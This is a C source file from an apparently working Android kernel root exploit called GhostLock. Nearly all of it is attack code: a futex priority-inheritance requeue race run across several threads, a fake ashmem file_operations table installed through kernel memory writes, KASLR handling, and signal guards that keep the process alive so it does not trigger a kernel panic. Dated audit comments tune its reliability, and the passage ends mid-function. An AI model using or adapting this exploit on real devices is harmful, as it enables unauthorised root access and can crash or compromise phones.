#include "common.h"

uint32_t f_wait;
uint32_t f_pi_target;
uint32_t f_pi_chain;
atomic_int waiter_ready;
atomic_int waiter_waiting;
atomic_int owner_started;
atomic_int owner_chain_done;
atomic_int route_done;
atomic_int waiter_tid;
atomic_int punch_consume_go;
atomic_int punch_consume_stop;
atomic_int punch_consume_active;
atomic_int consumer_calls;
atomic_int consumer_success;
atomic_int main_route_delay_usec;
atomic_int pipe_prepare_request;
atomic_int pipe_prepare_done;
int memfd_leak;
// AUDIT R42: bionic 无 pthread_timedjoin_np，用线程退出标志实现有界 join。
static atomic_int route_waiter_exited;
static atomic_int route_consumer_exited;

/*
 * AUDIT A-1 (round 7, 2026-12-12): these four route functions run while
 * *ashmem_misc.fops == fake_fops (main.c:611 arms the custom write, :625 calls
 * run_main_route_threads(), :685 restores). ANY exit() from here skips
 * try_cfi_stage()'s fail: restore AND main.c's restore_real_fops_or_park(),
 * leaving a dangling file_operations table -> the next open("/dev/ashmem")
 * walks a freed table -> PANIC_ON_OOPS.
 *
 * That is the same bug class as rounds 3/4 (audit §17/§18), but it survived
 * them because main.c was never in _verify_build.py's DIRTY_WINDOW_FUNCS — the
 * "38 functions verified / BUILD-CHECK PASS" output was a false positive
 * caused by missing coverage, not by clean code.
 *
 * The fix is NOT a blind pr_error -> pr_warning replacement: the exit paths
 * below are HANDSHAKE points, and a thread that returns early without
 * publishing its flag hangs its peers forever (run_main_route_threads waits on
 * route_done, waiter_thread waits on owner_chain_done). So each failure below
 * publishes the flags its peers depend on, and route_done is written UNLESS the
 * destructive store may already have landed.
 */
void *waiter_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();

  int tid = (int)syscall(SYS_gettid);
  atomic_store(&waiter_tid, tid);

  if (futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    /*
     * AUDIT A-1: was pr_error() -> exit. This is the PI deadlock path (see
     * slide.c:402: FUTEX returns EDEADLK on this kernel by design), so it is
     * a realistic failure, not a theoretical one.
     *
     * Nothing destructive has happened yet (the store is performed inside
     * do_pselect_fake_lock_route, which we now never reach), so reporting a
     * miss via route_done is safe and lets the caller go through
     * restore_real_fops_or_park() instead of dying mid-window.
     */
    pr_warning("waiter lock chain errno=%d — aborting route (no destructive "
               "store performed)\n", errno);
    fsync(STDERR_FILENO);
    atomic_store(&waiter_ready, 1);
    atomic_store(&waiter_waiting, 1);
    /*
     * AUDIT A-8 (round 21, 2026-12-12): publish owner_started here as well.
     *
     * Without it, owner_thread's bounded wait (5000 x 1ms, keyed on
     * waiter_ready) sees waiter_ready=1 and falls through, then unconditionally
     * sets owner_started and calls FUTEX_LOCK_PI(&f_pi_chain) on the SAME lock
     * this thread just failed to lock. On a corrupted PI chain that call can
     * block indefinitely: not a CPU burn, but a thread that never returns and a
     * handshake flag that stays 0 forever.
     *
     * Publishing owner_started=1 here does NOT stop owner_thread from calling
     * FUTEX_LOCK_PI — it cannot be cancelled from outside — it only makes the
     * state honest for the caller's handshake loop (main.c:363 checks
     * waiter_waiting && owner_started) and for anyone reading the flags to
     * decide whether the route is still making progress. The real point of this
     * store is that this early-return path no longer leaves a flag permanently
     * unset while claiming to abort the route.
     */
    atomic_store(&owner_started, 1);
    atomic_store(&owner_chain_done, 1);
    atomic_store(&route_done, 1);
    atomic_store(&route_waiter_exited, 1);
    return NULL;
  }

  atomic_store(&waiter_ready, 1);
  /*
   * AUDIT A-1: bounded wait. owner_thread may block forever inside
   * FUTEX_LOCK_PI (that is the exploit's deadlock mechanism), in which case
   * this loop used to spin at 1ms for the rest of the uptime.
   */
  for (int i = 0; i < 5000 && !atomic_load(&owner_started); i++) {
    usleep(1000);
  }
  if (!atomic_load(&owner_started)) {
    /*
     * AUDIT A-8 (round 21): this is the mirror case of the early return above —
     * HERE owner_started is genuinely still 0 because owner_thread never got
     * that far within 5s. Deliberately do NOT force it to 1: that flag means
     * "the owner has entered the PI chain", which is false, and the caller's
     * handshake loop (main.c:363) relies on that difference to tell "owner is
     * slow" apart from "owner is in the chain".
     *
     * What we DO publish is route_done, which is the caller's authoritative
     * "this attempt is over, stop waiting on me" signal. owner_thread keeps its
     * own bounded wait keyed on waiter_ready (already 1 at this point), so it
     * will proceed on its own schedule; if it then blocks in FUTEX_LOCK_PI that
     * is the intended permanent exploit state (it parks forever by design and
     * is never joined).
     */
    pr_warning("waiter: owner_started timeout after 5000ms — reporting route "
               "miss (owner never entered the PI chain)\n");
    fsync(STDERR_FILENO);
    atomic_store(&waiter_waiting, 1);
    atomic_store(&owner_chain_done, 1);
    atomic_store(&route_done, 1);
    atomic_store(&route_waiter_exited, 1);
    return NULL;
  }

  struct timespec timeout;
  struct timespec *timeoutp = &timeout;
  /*
   * AUDIT A-1: was SYSCHK(clock_gettime(...)) = exit(-1). CLOCK_MONOTONIC is
   * always present on this kernel; treat failure as "no timeout" rather than
   * as a reason to abandon the process inside the dirty window.
   *
   * NOTE: "no timeout" must be a NULL pointer, NOT a zeroed timespec — for
   * FUTEX_WAIT_REQUEUE_PI a {0,0} timeout means "return immediately with
   * ETIMEDOUT", which would break the route instead of widening it.
   */
  if (clock_gettime(CLOCK_MONOTONIC, &timeout) != 0) {
    pr_warning("waiter: clock_gettime errno=%d — waiting without a timeout\n",
               errno);
    fsync(STDERR_FILENO);
    timeoutp = NULL;
  } else {
    timeout.tv_sec += ROUTE_WAIT_SECONDS;
  }

  atomic_store(&waiter_waiting, 1);
  futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, timeoutp, &f_pi_target, 0);

  /* AUDIT R42 (D3): abort 置位时绝不进入 do_pselect_fake_lock_route。 */
  if (atomic_load(&route_abort_flag)) {
    atomic_store(&route_done, 1);
    atomic_store(&route_waiter_exited, 1);
    return NULL;
  }

  do_pselect_fake_lock_route();
  /*
   * AUDIT A-1: route_done is published here precisely because every
   * destructive-store path is now behind us. run_main_route_threads() uses
   * it as the "you may restore now" signal.
   */
  atomic_store(&route_done, 1);

  futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  /* AUDIT A-1: bounded (was unbounded 1ms spin if owner_chain_done never came). */
  for (int i = 0; i < 5000 && !atomic_load(&owner_chain_done); i++) {
    usleep(1000);
  }
  atomic_store(&route_waiter_exited, 1);
  return NULL;
}

void *owner_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();

  long lock_target = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (lock_target != 0) {
    /*
     * AUDIT A-1 (round 7): was pr_error() -> exit(-1) while *ashmem_misc.fops
     * was the fake table. Exiting here skips both restore owners and turns a
     * missed route into a dangling-fops panic.
     *
     * Without pi_target there is no deadlock to exploit, so this attempt is a
     * guaranteed miss — but a MISS is recoverable (main.c restores and
     * returns), whereas an exit inside the window is not. Publish the handshake
     * flags so the peers cannot hang waiting for this thread, then give up.
     */
    pr_warning("owner lock target errno=%d — route will miss, not exiting "
               "(fops still needs restoring)\n", errno);
    fsync(STDERR_FILENO);
    atomic_store(&waiter_ready, 1);
    atomic_store(&owner_started, 1);
    atomic_store(&owner_chain_done, 1);
    return NULL;
  }

  /* AUDIT A-1: bounded (was an unbounded 1ms spin). */
  for (int i = 0; i < 5000 && !atomic_load(&waiter_ready); i++) {
    usleep(1000);
  }

  atomic_store(&owner_started, 1);
  futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&owner_chain_done, 1);

  for (;;) {
    /*
     * AUDIT D-4 (round 5, 2026-12-12): this thread lives until the PROCESS
     * dies, and the exploit deliberately parks instead of exiting
     * (park_forever()). sleep(1) therefore costs one timer wakeup per second
     * for the entire remaining uptime, on a core we may share with the
     * consumer. Nothing observes this thread after owner_chain_done (set
     * above) — waiter_thread is its only reader and it has already returned.
     * 30s is still far below any watchdog and cuts the wakeups 30x.
     */
    sleep(30);
  }
}

/* AUDIT R42 (D2): 分段 usleep（每段 <=2ms），每段前后检查 abort/stop。 */
static void consumer_sleep_abortable(int usec) {
  while (usec > 0) {
    if (atomic_load(&route_abort_flag) || atomic_load(&punch_consume_stop)) {
      return;
    }
    int chunk = usec > 2000 ? 2000 : usec;
    usleep((useconds_t)chunk);
    usec -= chunk;
  }
}

/* AUDIT R42: 限时 join（bionic 未提供 pthread_timedjoin_np）：先轮询目标线程
 * 的退出标志（每段 1ms），置位后再 pthread_join 确保立即回收；超时则不调
 * join，交由调用方保持 crash guard 并 park_forever。0 表示 join 成功。 */
static int join_thread_timed(pthread_t t, atomic_int *exited_flag,
                            int timeout_ms) {
  for (int i = 0; i < timeout_ms; i++) {
    if (atomic_load(exited_flag)) {
      pthread_join(t, NULL);
      return 0;
    }
    usleep(1000);
  }
  return ETIMEDOUT;
}

void *consumer_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  /*
   * AUDIT A-1 (round 7): pin_to_core() is `static inline` and SYSCHK()s
   * sched_setaffinity, i.e. an implicit exit(-1) inside the dirty window. The
   * soft variant only warns. Affinity here is a timing optimisation (keep the
   * consumer off the waiter's core); losing it degrades the route, it does not
   * justify killing the process with a fake fops table installed.
   */
  pin_to_core_soft(CONSUMER_CORE);

  int seen = 0;

  while (!atomic_load(&punch_consume_stop) && !atomic_load(&route_abort_flag)) {
    int seq = atomic_load(&punch_consume_go);
    if (seq == 0 || seq == seen) {
      /*
       * AUDIT D-1 (round 5, 2026-12-12): was `__asm__ volatile("yield")`.
       * On arm64 that is the YIELD instruction: a hint that does NOT
       * deschedule the thread. This thread is pinned to CONSUMER_CORE, so
       * the old code pegged one CPU core at 100% for the whole idle part of
       * every run — i.e. between pselect attempts (each attempt re-prepares
       * the kernel page, which takes seconds) and, far worse, FOREVER when
       * the exploit parks (park_forever() keeps the process alive until
       * reboot, and the spin thread dies only with the process).
       *
       * sleep instead. The latency budget is enormous: the consumer's own
       * post-go path already sleeps 50ms (PSELECT_CONSUMER_BURST / the
       * measured a.so timing), so 500us of poll granularity cannot change
       * the PI-walk timing that actually matters.
       */
      consumer_sleep_abortable(500);
      continue;
    }

    seen = seq;
    int tid = atomic_load(&waiter_tid);
    int calls_this_seq = 0;
    while (!atomic_load(&punch_consume_stop) &&
           !atomic_load(&route_abort_flag) &&
           atomic_load(&punch_consume_go) == seq) {
      int delay_usec = atomic_load(&main_route_delay_usec);
      if (delay_usec > 0) {
        consumer_sleep_abortable(delay_usec);
      }
      if (atomic_load(&punch_consume_stop) ||
          atomic_load(&route_abort_flag) ||
          atomic_load(&punch_consume_go) != seq) {
        break;
      }
      for (int burst = 0; burst < PSELECT_CONSUMER_BURST_CALLS; burst++) {
        if (atomic_load(&punch_consume_stop) ||
            atomic_load(&route_abort_flag) ||
            atomic_load(&punch_consume_go) != seq) {
          break;
        }
        /*
         * AUDIT R42 (F3): 单一原子 in_flight 计数（复用 punch_consume_active）。
         * 进入临界区先加 1 再二次复核 go==seq 且 !stop；完成所有计数更新后
         * 才减 1。主线程清 go 后轮询 in_flight==0 即与临界区互斥，消除 TOCTOU。
         */
        atomic_fetch_add(&punch_consume_active, 1);
        if (atomic_load(&punch_consume_stop) ||
            atomic_load(&route_abort_flag) ||
            atomic_load(&punch_consume_go) != seq) {
          atomic_fetch_sub(&punch_consume_active, 1);
          continue;
        }
        atomic_fetch_add(&consumer_calls, 1);
        int consumer_nice = PSELECT_CONSUMER_NICE;
        errno = 0;
        long sched_ret = sched_setattr_tid(tid, consumer_nice);
        /* JoinChang: if sched_setattr fails, FUTEX_LOCK_PI still walks PI. */
        if (sched_ret != 0) {
          struct timespec ft = {.tv_sec = 0, .tv_nsec = 50000000};
          long fret = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, &ft, NULL, 0);
          if (fret == 0) {
            futex_op(&f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
            /* AUDIT R42 (F1): 普通加锁兜底成功不改写 sched_ret，
             * 不计入 consumer_success。 */
          }
        }
        if (sched_ret == 0) {
          atomic_fetch_add(&consumer_success, 1);
        }
        atomic_fetch_sub(&punch_consume_active, 1);
        calls_this_seq++;
        if (calls_this_seq >= CONSUMER_MAX_CALLS) {
          atomic_store(&punch_consume_go, 0);
          break;
        }
      }
    }
  }

  atomic_store(&route_consumer_exited, 1); /* AUDIT R42 (D2) */
  return NULL;
}

void reset_main_route_state(void) {
  f_wait = 0;
  f_pi_target = 0;
  f_pi_chain = 0;
  atomic_store(&waiter_ready, 0);
  atomic_store(&waiter_waiting, 0);
  atomic_store(&owner_started, 0);
  atomic_store(&owner_chain_done, 0);
  atomic_store(&route_done, 0);
  atomic_store(&waiter_tid, 0);
  atomic_store(&punch_consume_go, 0);
  atomic_store(&punch_consume_stop, 0);
  atomic_store(&punch_consume_active, 0);
  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  atomic_store(&main_route_delay_usec, PSELECT_ENTER_DELAY_USEC);
  atomic_store(&pipe_prepare_request, 0);
  atomic_store(&pipe_prepare_done, 0);
  cfi_last_step = 0;
  cfi_last_errno = 0;
}

void run_main_route_threads(void) {
  // AUDIT R42 (D1): 进入路由前清 abort 标志。
  atomic_store(&route_abort_flag, 0);
  reset_main_route_state();
  atomic_store(&route_waiter_exited, 0);
  atomic_store(&route_consumer_exited, 0);

  /*
   * AUDIT A-1 (round 7, 2026-12-12): these three were SYSCHK(pthread_create(...))
   * = printf + exit(-1), executed while *ashmem_misc.fops was already the fake
   * table. Verified in the emitted assembly: run_main_route_threads contained
   * exactly one `bl exit`, reached from .L.str.3 / .L.str.4 (the waiter/owner
   * create sites). That was the single most likely of the five dirty-window
   * exits to fire, because EAGAIN on thread creation is ordinary under memory
   * pressure and this exploit deliberately runs allocation-heavy grooms.
   *
   * A failed create must therefore degrade the route, not kill the process:
   * route_done is published so the caller proceeds to
   * restore_real_fops_or_park() (the store has not happened yet at this point),
   * and the counters stay 0 so the route is reported as a miss.
   */
  pthread_t waiter;
  pthread_t owner;
  pthread_t consumer;

  if (pthread_create(&waiter, NULL, waiter_thread, NULL) != 0) {
    /*
     * Nothing was started and no kernel store has happened (the custom write
     * is only ARMED by set_pselect_write_mode; the store is performed inside
     * do_pselect_fake_lock_route, which never runs). Returning leaves
     * consumer_success == 0, so the caller reports a miss and goes through
     * restore_real_fops_or_park() — which is a no-op here.
     */
    pr_warning("route: pthread_create(waiter) failed errno=%d — aborting route "
               "(no destructive store performed)\n", errno);
    fsync(STDERR_FILENO);
    atomic_store(&route_abort_flag, 1); /* AUDIT R42 */
    return;
  }
  if (pthread_create(&owner, NULL, owner_thread, NULL) != 0) {
    pr_warning("route: pthread_create(owner) failed errno=%d — aborting route "
               "(no destructive store performed)\n", errno);
    fsync(STDERR_FILENO);
    /* AUDIT R42 (D3): 先置 abort 并唤醒 f_wait 上的 waiter，再限时 join，
     * 杜绝无 consumer 的 waiter 跑 do_pselect_fake_lock_route。 */
    atomic_store(&route_abort_flag, 1);
    atomic_store(&punch_consume_stop, 1);
    /*
     * waiter_thread is blocked waiting for owner_started. Publish every flag
     * it could be waiting on so it unwinds on its own, then reap it.
     * Joining is bounded: waiter_thread's remaining waits all have deadlines.
     */
    atomic_store(&owner_started, 1);
    atomic_store(&owner_chain_done, 1);
    atomic_store(&waiter_ready, 1);
    atomic_store(&route_done, 1);
    futex_op(&f_wait, FUTEX_WAKE_PRIVATE, 0x7fffffff, NULL, NULL, 0);
    if (join_thread_timed(waiter, &route_waiter_exited, 5000) != 0) {
      arm_kernel_dirty_guard();
      park_forever("pthread_create(owner) cleanup could not join aborted "
                   "waiter; refusing to continue with an orphan thread.");
    }
    return;
  }
  if (pthread_create(&consumer, NULL, consumer_thread, NULL) != 0) {
    /*
     * The consumer performs the PI walk, so without it the route cannot
     * succeed. Still not fatal: report a miss and let the caller restore.
     *
     * NOTE: do NOT pthread_join(owner) here. owner_thread intentionally parks
     * in `for (;;) sleep(30)` after setting owner_chain_done (it must keep
     * holding f_pi_chain — that is part of the exploit's state), so joining it
     * would block this function forever. Only waiter_thread is joinable.
     */
    pr_warning("route: pthread_create(consumer) failed errno=%d — route will "
               "miss, restoring instead of exiting\n", errno);
    fsync(STDERR_FILENO);
    /* AUDIT R42 (D3): 同上，无 consumer 时立即终止 waiter 的后续路由。 */
    atomic_store(&route_abort_flag, 1);
    atomic_store(&punch_consume_stop, 1);
    atomic_store(&owner_started, 1);
    atomic_store(&owner_chain_done, 1);
    atomic_store(&waiter_ready, 1);
    atomic_store(&route_done, 1);
    futex_op(&f_wait, FUTEX_WAKE_PRIVATE, 0x7fffffff, NULL, NULL, 0);
    if (join_thread_timed(waiter, &route_waiter_exited, 5000) != 0) {
      arm_kernel_dirty_guard();
      park_forever("pthread_create(consumer) cleanup could not join aborted "
                   "waiter; refusing to continue with an orphan thread.");
    }
    return;
  }

  /*
   * AUDIT A-1 (round 7): break on route_done as well. waiter_thread now gives
   * up after a bounded wait and publishes route_done WITHOUT owner_started
   * ever becoming 1, so waiting only on the two handshake flags would hang
   * here forever — trading an exit() for a deadlock.
   */
  for (int i = 0; i < 30000; i++) {
    if (atomic_load(&route_done)) {
      break;
    }
    if (atomic_load(&waiter_waiting) && atomic_load(&owner_started)) {
      break;
    }
    usleep(1000);
  }

  /* Custom-write route uses delay=0; keep short settle before requeue. */
  usleep(20000);
  errno = 0;
  futex_op(&f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);

  /*
   * AUDIT A-7 (round 12, 2026-12-12): bound this wait — and make the deadline
   * SHORTER than the operator's kill deadline.
   *
   * do_pselect_fake_lock_route() can legitimately block (it drives the
   * pselect/PI walk), and if it never returns, route_done is never published.
   * The pre-round-7 unbounded loop then spun here at 2ms forever with a fake
   * fops table installed.
   *
   * Round 7 added a 150s deadline here but still executed
   * `pthread_join(waiter, NULL)` unconditionally further down. That
   * "protection" was fake for two independent reasons:
   *
   *   1. 150s > tools/start.sh's default 115s SIGKILL, so on the normal
   *      operator path the branch could NEVER run — it was dead code that
   *      only looked like a guard.
   *   2. Whenever it did run (manual `LD_PRELOAD=... /system/bin/true` with no
   *      `timeout`, or GHOSTLOCK_TIMEOUT=200), it printed "restoring instead
   *      of spinning" and then blocked in join(waiter) anyway. waiter_thread
   *      sits in do_pselect_fake_lock_route(), whose worst case is far beyond
   *      150s: PSELECT_CFI_ROUTE_ATTEMPTS=24 x PSELECT_TIMEOUT_SEC=5 is 120s
   *      of pselect alone, plus FOPS_KERNEL_PAGE_SETUP_ATTEMPTS=72 page-prep
   *      retries and PIPE_MAX_ATTEMPTS=12 install retries. So the log lied,
   *      and the caller never reached restore_real_fops_or_park() — the only
   *      authority that puts the real fops table back. start.sh's SIGKILL
   *      then lands inside the dirty window -> dangling fops -> panic.
   *
   * 90s at 1ms: start.sh kills at 115s, leaving ~25s for the caller's
   * restore_real_fops_or_park() (a configfs read + write, sub-second) and its
   * recovery logging. A deadline that can never fire before the kill is not a
   * deadline.
   */
  int route_completed = 0;
  int waiter_abandoned = 0;
  for (int i = 0; i < 90000; i++) { /* 90s at 1ms; start.sh kills at 115s */
    if (atomic_load(&route_done)) {
      route_completed = 1;
      break;
    }
    if (atomic_exchange(&pipe_prepare_request, 0)) {
      pipebuf_page_base = prepare_pipe_buffer_page();
      atomic_store(&pipe_prepare_done, 1);
    }
    usleep(1000);
  }
  if (!route_completed) {
    /*
     * The route is still in flight inside waiter_thread and we stop waiting
     * for it here — that is the whole point of A-7. The main thread takes
     * over the restore duty; the waiter becomes an orphan that dies with the
     * process.
     */
    waiter_abandoned = 1;
    // AUDIT R42 (D1): 超时立即置 route_abort_flag 和 punch_consume_stop。
    atomic_store(&route_abort_flag, 1);
    atomic_store(&punch_consume_stop, 1);
    pr_warning("route: route_done timeout after 90s — abandoning waiter, "
               "main thread restores fops from here\n");
    fsync(STDERR_FILENO);
  } else if (atomic_exchange(&pipe_prepare_request, 0)) {
    pipebuf_page_base = prepare_pipe_buffer_page();
    atomic_store(&pipe_prepare_done, 1);
  }

  /*
   * AUDIT D-1 (round 5, 2026-12-12): retire the consumer instead of leaking it.
   *
   * punch_consume_stop was only ever STORED as 0 (main.c:151 here and
   * fops.c:492) and never as 1 anywhere in the tree, so consumer_thread's
   * outer `while (!punch_consume_stop)` could not terminate. Once
   * run_main_route_threads() returns, the PI walk is finished for good —
   * every do_pselect_fake_lock_route() route attempt (and the try_cfi_stage()
   * it calls) runs INSIDE waiter_thread, i.e. before route_done is set — so
   * nothing needs the consumer afterwards.
   *
   * Why this matters for power: the exploit never exits on the park paths
   * (park_forever() holds the process until reboot). An unretired consumer
   * would keep waking forever in the process that is deliberately parked, so
   * the cost outlives the run by the whole uptime. Join is deterministic:
   * the loop body sleeps at most 500us and re-checks the flag each pass.
   *
   * AUDIT A-7 (round 12): on the abandoned-waiter path the waiter may still be
   * inside that PI walk when the consumer is retired here. That can only abort
   * a route we have already given up on — the caller restores the real fops
   * table regardless — whereas leaving the consumer running would keep it
   * touching f_wait/f_pi_target across the restore. Keep this join.
   */
  atomic_store(&punch_consume_stop, 1);

  /*
   * AUDIT A-7 (round 12): warn BEFORE the (bounded) consumer join so the
   * "restore NOW" message is not delayed behind any cleanup.
   */
  if (waiter_abandoned) {
    pr_warning("route: waiter ABANDONED (still inside do_pselect_fake_lock_"
               "route) — caller must restore fops NOW\n");
    fsync(STDERR_FILENO);
  }

  /* AUDIT R42 (D2): consumer 限时 5s join；若超时或 waiter 被遗弃，主线程
   * 绝不继续 clear_pselect_write / try_cfi_stage / 退出，保持 crash guard
   * armed 直接 park_forever，避免孤儿线程继续破坏。 */
  int consumer_join_rc =
      join_thread_timed(consumer, &route_consumer_exited, 5000);
  if (waiter_abandoned || consumer_join_rc != 0) {
    pr_warning("route: orphan thread state (waiter_abandoned=%d "
               "consumer_join_rc=%d) — keeping crash guard armed and "
               "parking forever instead of restoring/exiting\n",
               waiter_abandoned, consumer_join_rc);
    fsync(STDERR_FILENO);
    arm_kernel_dirty_guard();
    park_forever("route left orphan waiter/consumer threads behind; parking "
                 "with crash guard armed so no thread touches restored or "
                 "freed kernel state.");
    return;
  }

  /*
   * AUDIT A-1 (round 7) / AUDIT A-7 (round 12, 2026-12-12): join topology.
   *
   * consumer_thread: ALWAYS joined. It is bounded — punch_consume_stop is set
   * above and its loop body sleeps at most 500us between checks, so the join
   * is deterministic even on the abandoned path.
   *
   * waiter_thread: joined ONLY when it actually finished (route_completed).
   * On the timeout path we deliberately do NOT join it. pthread_join has no
   * timeout, and waiter is stuck inside do_pselect_fake_lock_route(), which
   * can run for hundreds of seconds (24 x 5s pselect + 72 page-prep retries +
   * 12 install retries). Joining it would re-create the very hang A-7 is
   * about: start.sh's 115s SIGKILL lands mid-window, the process dies with a
   * fake fops table installed, and the next open("/dev/ashmem") walks freed
   * memory -> PANIC_ON_OOPS.
   *
   * Orphaning it is safe by construction:
   *   - the caller's restore_real_fops_or_park() is the single restore
   *     authority and does not depend on waiter having returned (it re-reads
   *     the slot via configfs, it does not consult waiter state);
   *   - this function is only reached after the destructive store has either
   *     completed or failed, and the restore reflects the slot either way;
   *   - the waiter dies with the process (the exploit either parks forever or
   *     exits through the barrier), so it cannot outlive the window messily.
   * Cleanup must never block recovery — the old code got that backwards.
   *
   * owner_thread: NEVER joined, on any path. It ends in `for (;;) sleep(30)`
   * while holding f_pi_chain — that is deliberate, permanent exploit state
   * (see owner_thread's own comment). Joining it blocks this function forever.
   * Do not add a join here.
   *
   * Net shape in the emitted assembly: `bl pthread_join` appears TWICE inside
   * this function (consumer, then the gated waiter) — a gated join is still a
   * call site. That is correct and expected. What must hold is that the
   * ABANDONED path reaches only the consumer join and never the waiter join;
   * verified on the .s: the warn block does `ldr x0, [sp,#8]` (consumer
   * handle) and `b .LBB4_8`, jumping PAST the `ldur x0, [x29,#-8]` that loads
   * the waiter handle. So the timeout path cannot join waiter even though the
   * `bl` instruction is shared by both paths.
   */
  if (!waiter_abandoned) {
    pthread_join(waiter, NULL);
  }
}



/*
 * AUDIT C-1/C-2/C-3 (round 2, 2026-12-05): single exit barrier for the fake
 * fops table.
 *
 * The destructive custom route installs *ashmem_misc.fops = fake_fops. If the
 * process exits while that pointer is live, the sprayed page is recycled and
 * the next open("/dev/ashmem") walks a freed table -> PANIC_ON_OOPS.
 *
 * The first fix round tried to handle this, but every "stay alive" branch sat
 * behind a pr_error() (which exits) and the gate flag was only assigned after
 * such an exit, so the whole block was dead code — proven from the compiled
 * assembly, where `sleep(3600)` was not emitted at all.
 *
 * This helper must therefore be called BEFORE any path that could return, and
 * it never returns while the kernel is unclean: it restores + verifies, and
 * parks forever if it cannot.
 */
/* AUDIT R42 (H-1): 真表判定同时接受 canon_addr（kaslr_done=1）与 p0_data_alias，
 * 比较时屏蔽低 2 位颜色位。 */
static int is_real_fops_value(uint64_t val) {
  uint64_t v = val & FOPS_PTR_MASK;
  if (v == (p0_data_alias(ASHMEM_FOPS) & FOPS_PTR_MASK)) {
    return 1;
  }
  if (kaslr_done && v == (canon_addr(ASHMEM_FOPS) & FOPS_PTR_MASK)) {
    return 1;
  }
  return 0;
}

static void restore_real_fops_or_park(void) {
  char *sc = getenv("GHOSTLOCK_FOPS_SKIP_CFI");
  int skip = sc && sc[0] == '1';
  if (!misc_fops_maybe_fake && !skip) {
    return; /* nothing we know of is installed */
  }
  /*
   * AUDIT R42 (H-1): 不重开 open_ashmem_device() 做 configfs。已打开的
   * g_fake_fops_fd 在 open 时已绑定假 f_op，槽位恢复为真表后依然可用
   * configfs_read_once / configfs_write_once。写回优先用 KASLR 无关的
   * p0_data_alias(ASHMEM_FOPS)。g_fake_fops_fd<0 时做有界重试（3 次）。
   * g_fake_fops_fd 所有权归 fops.c，本函数绝不关闭它。
   */
  uintptr_t misc_slot = data_addr(ASHMEM_MISC_FOPS);
  uint64_t real_fops = p0_data_alias(ASHMEM_FOPS);
  ssize_t wr = -1, rr = -1, cur_r = -1;
  uint64_t cur = 0, chk = 0;

  for (int attempt = 0; attempt < 3; attempt++) {
    int rfd = g_fake_fops_fd;
    if (rfd < 0) {
      usleep(10000);
      continue;
    }
    cur_r = configfs_read_once(rfd, misc_slot, &cur, sizeof(cur));
    if (cur_r == (ssize_t)sizeof(cur) && is_real_fops_value(cur)) {
      pr_info("【清理】misc.fops 已是真实表，无需恢复\n");
      fsync(STDERR_FILENO);
      misc_fops_maybe_fake = 0;
      return;
    }
    wr = configfs_write_once(rfd, misc_slot, &real_fops, sizeof(real_fops));
    chk = 0;
    rr = configfs_read_once(rfd, misc_slot, &chk, sizeof(chk));
    if (rr == (ssize_t)sizeof(chk) && is_real_fops_value(chk)) {
      pr_success("【清理】已恢复真实 misc.fops（避免悬空 fops）\n");
      fsync(STDERR_FILENO);
      misc_fops_maybe_fake = 0;
      return;
    }
    usleep(10000);
  }
  pr_warning("【失败 清理】misc.fops 恢复失败 (fd=%d w=%zd r=%zd cur_r=%zd "
             "cur=%016llx got=%016llx want=%016llx)\n",
             g_fake_fops_fd, wr, rr, cur_r, (unsigned long long)cur,
             (unsigned long long)chk, (unsigned long long)real_fops);
  fsync(STDERR_FILENO);
  arm_kernel_dirty_guard();
  park_forever("*ashmem_misc.fops could not be restored to the real table; "
               "exiting would recycle the page the kernel still points at.");
}

/* Round 43: after UMH workqueue touched the sprayed page, _exit() closes reclaim_sv
 * and frees that page back to buddy while kernel list/PI/file structures may still
 * hold pointers into it (observed twice: binder:3321_9 and ART ReferenceQueueD
 * panicking in __arm64_sys_close 11-45s AFTER payload exit). Pin pages resident
 * until reboot. crash_guard is re-armed so even SIGTERM parks instead of exiting;
 * start.sh detects GHOSTLOCK_PINNED_RESIDENT and never kills or waits on us. */
__attribute__((noreturn)) static void pin_pages_resident_forever(const char *why) {
  /* Arm BEFORE any logging so no signal can kill us and release fds here.
   * stdout/stderr are _IONBF (set_unbuffer), no fflush(NULL) lock needed. */
  arm_kernel_dirty_guard();
  pr_warning("GHOSTLOCK_PINNED_RESIDENT pid=%d (%s)\n", getpid(), why);
  pr_warning("[!] Keeping sprayed page pinned resident until reboot (do NOT kill this pid).\n");
  fsync(STDOUT_FILENO);
  fsync(STDERR_FILENO);
  for (;;) {
    pause();
  }
}

/* Early-exit funnel guard: if slide dirtied boot_id/loggers and repair has not
 * yet been verified, try one repair pass if fake-fops fd exists, else emit
 * ROOT_VERDICT=BOOTID_UNREPAIRED so start.sh maps this run to rc=6 even when
 * /proc boot_id text happens to look clean. Never pins/exits by itself. */
static void report_bootid_unrepaired_on_exit(const char *where) {
  if (slide_bootid_verified) return;
  if (g_fake_fops_fd >= 0) restore_slide_boot_id(g_fake_fops_fd);
  if (slide_bootid_verified) return;
  pr_warning("ROOT_VERDICT=BOOTID_UNREPAIRED\n");
  pr_warning("[!] %s: boot_id/loggers state UNCONFIRMED clean before exit. "
             "Normal REBOOT REQUIRED before relying on apps or re-running "
             "GhostLock; do NOT re-run in this boot.\n", where);
  fsync(STDOUT_FILENO);
  fsync(STDERR_FILENO);
}

int run_exploit(int argc, char **argv) {
  (void)argc;
  (void)argv;

  disable_rseq_for_thread();
  /*
   * AUDIT C-4 (round 2, 2026-12-05): install crash guards before anything can
   * leave the kernel half-modified. From here on SIGINT (Ctrl-C), SIGTERM
   * (the documented `timeout 115` wrapper), SIGHUP, SIGQUIT and SIGPIPE park
   * the process instead of killing it — a kill during the fake-fops window
   * frees the sprayed page while *misc.fops still points into it.
   */
  install_crash_guards();
  set_unbuffer();
  /* Snapshot true boot_id up front (covers FORCE_KASLR_BASE and all branches)
   * before any slide pselect can overwrite the render slot. */
  if (slide_true_bootid_len == 0) {
    int sfd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
